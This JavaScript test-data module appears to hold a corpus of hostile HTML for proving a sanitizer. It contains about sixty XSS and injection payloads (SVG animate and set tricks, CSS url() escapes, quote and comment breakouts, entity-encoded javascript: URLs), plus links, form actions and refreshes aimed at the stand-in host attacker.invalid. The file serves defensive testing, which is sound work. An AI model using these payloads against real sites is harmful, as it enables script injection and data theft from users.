/**
 * scripts/sanitizer-corpus.mjs — Hostile Markup for the Sanitizer Proof
 *
 * Data only: the payloads `sanitizer-proof.mjs` sends through the sanitizer.
 * Every payload reports its own execution by calling `__mark('<id>')`, so a
 * run names the vector that survived instead of only counting hits.
 *
 * The groups are the ways a string sanitizer can disagree with the HTML
 * tokenizer about where markup starts and ends:
 *   svg    SMIL animation elements that write an attribute onto their parent
 *   css    `url()` and its relatives in a style attribute
 *   quote  a quote inside an unquoted value hides the attributes behind it
 *   raw    raw-text elements end at `</name`, not at a quote-balanced `>`
 *   note   comments and bogus comments close earlier than a quote scan thinks
 *   entity entities the browser decodes and a partial decoder does not
 *   url    adjacent paths that turn a click or a submit into a request
 */

const mark = (id) => `__mark('${id}')`;
/** Passes the image whitelist and decodes, so a surviving `onerror` is the only signal a payload can give. */
const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';
const HOST = 'https://attacker.invalid';
const vector = (id, html) => ({ id, html });

export const HOSTILE = [
  // svg — SMIL
  vector('svg-animate-href', `<svg><a><animate attributeName="href" values="javascript:${mark('svg-animate-href')}" /><text x="20" y="20">Click</text></a></svg>`),
  vector('svg-animate-href-unquoted', `<svg><a><animate attributeName=href values=javascript:${mark('svg-animate-href-unquoted')} /><text x=20 y=20>Click</text></a></svg>`),
  vector('svg-animate-xlink-href', `<svg><a><animate attributeName="xlink:href" values="javascript:${mark('svg-animate-xlink-href')}" /><text x="20" y="20">Click</text></a></svg>`),
  vector('svg-set-href', `<svg><a><set attributeName="href" to="javascript:${mark('svg-set-href')}" /><text x="20" y="20">Click</text></a></svg>`),
  vector('svg-set-onclick', `<svg><set attributeName="onclick" to="${mark('svg-set-onclick')}" /><rect width="90" height="90" /></svg>`),
  vector('svg-set-onfocus', `<svg tabindex="1"><set attributeName="onfocus" to="${mark('svg-set-onfocus')}" /><rect width="90" height="90" /></svg>`),
  vector('svg-animatemotion', `<svg><animateMotion path="M0 0 L10 10" /><rect width="90" height="90" onclick="${mark('svg-animatemotion')}" /></svg>`),
  vector('svg-foreignobject', `<svg><foreignObject width="90" height="90"><img src="${PNG}" title=x" onerror="${mark('svg-foreignobject')}"></foreignObject></svg>`),
  vector('svg-use-href', `<svg><use href="${HOST}/use.svg#a" /></svg>`),
  vector('svg-image-href', `<svg><image href="${HOST}/image.png" /></svg>`),
  vector('svg-onload', `<svg onload="${mark('svg-onload')}"></svg>`),
  vector('svg-a-href', `<svg><a href="javascript:${mark('svg-a-href')}"><text x="20" y="20">Click</text></a></svg>`),
  vector('svg-a-xlink', `<svg><a xlink:href="javascript:${mark('svg-a-xlink')}"><text x="20" y="20">Click</text></a></svg>`),
  // An HTML element inside foreign content closes the svg early for the browser.
  vector('svg-breakout', `<svg><p><img src="${PNG}" title=x" onerror="${mark('svg-breakout')}"></p></svg>`),
  // The self-closing mark is not honoured on an HTML element, so these close the svg too.
  vector('svg-breakout-selfclosing', `<svg><p/><img src="${PNG}" title=x" onerror="${mark('svg-breakout-selfclosing')}"></svg>`),
  vector('svg-breakout-font', `<svg><font face="a"/><img src="${PNG}" title=x" onerror="${mark('svg-breakout-font')}"></svg>`),
  vector('svg-selfclosing', `<svg onload="${mark('svg-selfclosing')}"/><p>after</p>`),

  // css — url() and relatives in a style attribute
  vector('css-url-quoted', `<p style="background-image:url('${HOST}/quoted.png')">x</p>`),
  vector('css-url-unquoted', `<p style="background:url(${HOST}/unquoted.png)">x</p>`),
  vector('css-url-protocol-relative', `<p style="background-image:url(//attacker.invalid/protocol-relative.png')">x</p>`),
  vector('css-url-entity', `<p style="background-image:&#x75;rl(${HOST}/entity.png)">x</p>`),
  vector('css-url-escape', `<p style="background-image:\\75\\72\\6c(${HOST}/escape.png)">x</p>`),
  vector('css-url-escape-paren', `<p style="background-image:\\75\\72\\6C\\28'${HOST}/escape-paren.png'\\29">x</p>`),
  vector('css-url-paren-entities', `<p style="background-image:url&lpar;${HOST}/lpar.png&rpar;">x</p>`),
  vector('css-url-quot-entity', `<p style="background-image:url(&quot;${HOST}/quot.png&quot;)">x</p>`),
  vector('css-url-comment', `<p style="background-image:url(/**/${HOST}/comment.png)">x</p>`),
  vector('css-image-set-string', `<p style="background-image:image-set('${HOST}/image-set.png' 1x)">x</p>`),
  vector('css-image-set-url', `<p style="background-image:image-set(url(${HOST}/image-set-url.png) 1x)">x</p>`),
  vector('css-cursor-url', `<p style="cursor:url(${HOST}/cursor.cur),auto">x</p>`),
  vector('css-list-style-image', `<ul style="list-style-image:url(${HOST}/list.png)"><li>x</li></ul>`),
  vector('css-at-import', `<p style="@import '${HOST}/import.css'">x</p>`),
  vector('css-behavior-binding', `<p style="behavior:url(${HOST}/behavior.htc);-moz-binding:url(${HOST}/binding.xml#xss)">x</p>`),
  vector('css-mixed', `<p style="color:red;background-color:#ffff00;font-size:12pt;text-align:center;background-image:url('${HOST}/mixed.png')">x</p>`),
  vector('css-unquoted-style', `<p style=background-image:url(${HOST}/unquoted-style.png)>x</p>`),

  // quote — a quote inside an unquoted value
  vector('quote-double', `<img src="${PNG}" title=x" onerror="${mark('quote-double')}">`),
  vector('quote-single', `<img src="${PNG}" alt=x' onerror='${mark('quote-single')}'>`),
  vector('quote-onclick', `<p title=a" onclick="${mark('quote-onclick')}">x</p>`),
  vector('quote-href', `<a title=x" href="javascript:${mark('quote-href')}">x</a>`),
  vector('quote-slash-separated', `<img/src="${PNG}"/onerror=${mark('quote-slash-separated')}>`),
  vector('quote-tag-name-noise', `<img=x onerror=${mark('quote-tag-name-noise')}><img" onerror=${mark('quote-tag-name-noise')}>`),

  // raw — raw-text elements
  vector('raw-xmp', `<xmp><a title="</xmp><img src="${PNG}" onerror=${mark('raw-xmp')}>">`),
  vector('raw-textarea', `<textarea><a title="</textarea><img src="${PNG}" onerror=${mark('raw-textarea')}>">`),
  vector('raw-title', `<title><a title="</title><img src="${PNG}" onerror=${mark('raw-title')}>">`),

  // note — comments and bogus comments
  vector('note-early-close', `<!--><img src="${PNG}" onerror=${mark('note-early-close')}-->`),
  vector('note-bang-close', `<!-- --!><img src="${PNG}" onerror=${mark('note-bang-close')}-->`),
  vector('note-attribute', `<!-- <p title=" --> <img src="${PNG}" onerror=${mark('note-attribute')}-->">`),
  vector('note-bogus', `<!foo <p title="x> <img src="${PNG}" onerror=${mark('note-bogus')}" > <b>bold</b>`),

  // entity — decoded by the browser, not by a partial decoder
  vector('entity-numeric-no-semicolon', `<a href="&#106avascript:${mark('entity-numeric-no-semicolon')}">x</a>`),
  vector('entity-newline', `<a href="java&NewLine;script:${mark('entity-newline')}">x</a>`),
  vector('entity-tab', `<a href="java&Tab;script:${mark('entity-tab')}">x</a>`),
  vector('entity-colon', `<a href="javascript&colon;${mark('entity-colon')}">x</a>`),
  vector('entity-srcset', `<img src="${PNG}" srcset="javascript:${mark('entity-srcset')} 1x">`),

  // url — a click or a submit becomes a request
  vector('url-ping', `<a href="/proof-link-target.html" ping="${HOST}/ping">x</a>`),
  vector('url-form-action', `<form action="${HOST}/form"><input type="text" name="q" value="v"><button>Go</button></form>`),
  vector('url-formaction', `<form><button formaction="javascript:${mark('url-formaction')}">Go</button></form>`),
  vector('url-table-background', `<table background="${HOST}/background.png"><tr><td>x</td></tr></table>`),
  vector('url-video-poster', `<video poster="${HOST}/poster.png" src="${HOST}/video.mp4" autoplay muted></video>`),
  vector('url-input-image', `<input type="image" src="${HOST}/input-image.png" alt="go">`),
  vector('url-math-xlink', `<math xlink:href="javascript:${mark('url-math-xlink')}"><mtext>click</mtext></math>`),
  vector('url-iframe-srcdoc', `<iframe srcdoc="<script>parent.${mark('url-iframe-srcdoc')}</script>"></iframe>`),
  vector('url-meta-refresh', `<meta http-equiv="refresh" content="0;url=${HOST}/refresh">`),
  vector('url-base-href', `<base href="${HOST}/"><a href="relative.html">x</a>`),
  vector('url-object-data', `<object data="${HOST}/object.html"></object>`),
];

/** Markup an imported document legitimately carries; it must arrive unchanged. */
export const LEGIT = {
  html: `<h1>LEGIT-HEADING</h1>
<p style="text-align: center; line-height: 1.5"><span style="color: #ff0000; background-color: #ffff00; font-family: Georgia, serif; font-size: 12pt">LEGIT-FORMATTED</span> <a href="https://example.com/spec">LEGIT-LINK</a> <a href="mailto:hi@example.com">LEGIT-MAIL</a> <a href="/docs/guide.html">LEGIT-RELATIVE</a></p>
<p style="margin: 0">LEGIT-PLAIN <code>a &lt; b</code> &amp; more</p>
<ul data-type="taskList"><li data-type="taskItem" data-checked="true"><input type="checkbox" checked="" disabled=""> LEGIT-TASK</li></ul>
<table><tbody><tr><td style="border: 1px solid #000000">LEGIT-CELL</td></tr></tbody></table>
<img src="${PNG}" alt="LEGIT-IMAGE">`,
  markers: ['LEGIT-HEADING', 'LEGIT-FORMATTED', 'LEGIT-LINK', 'LEGIT-MAIL', 'LEGIT-RELATIVE', 'LEGIT-PLAIN', 'LEGIT-TASK', 'LEGIT-CELL'],
};
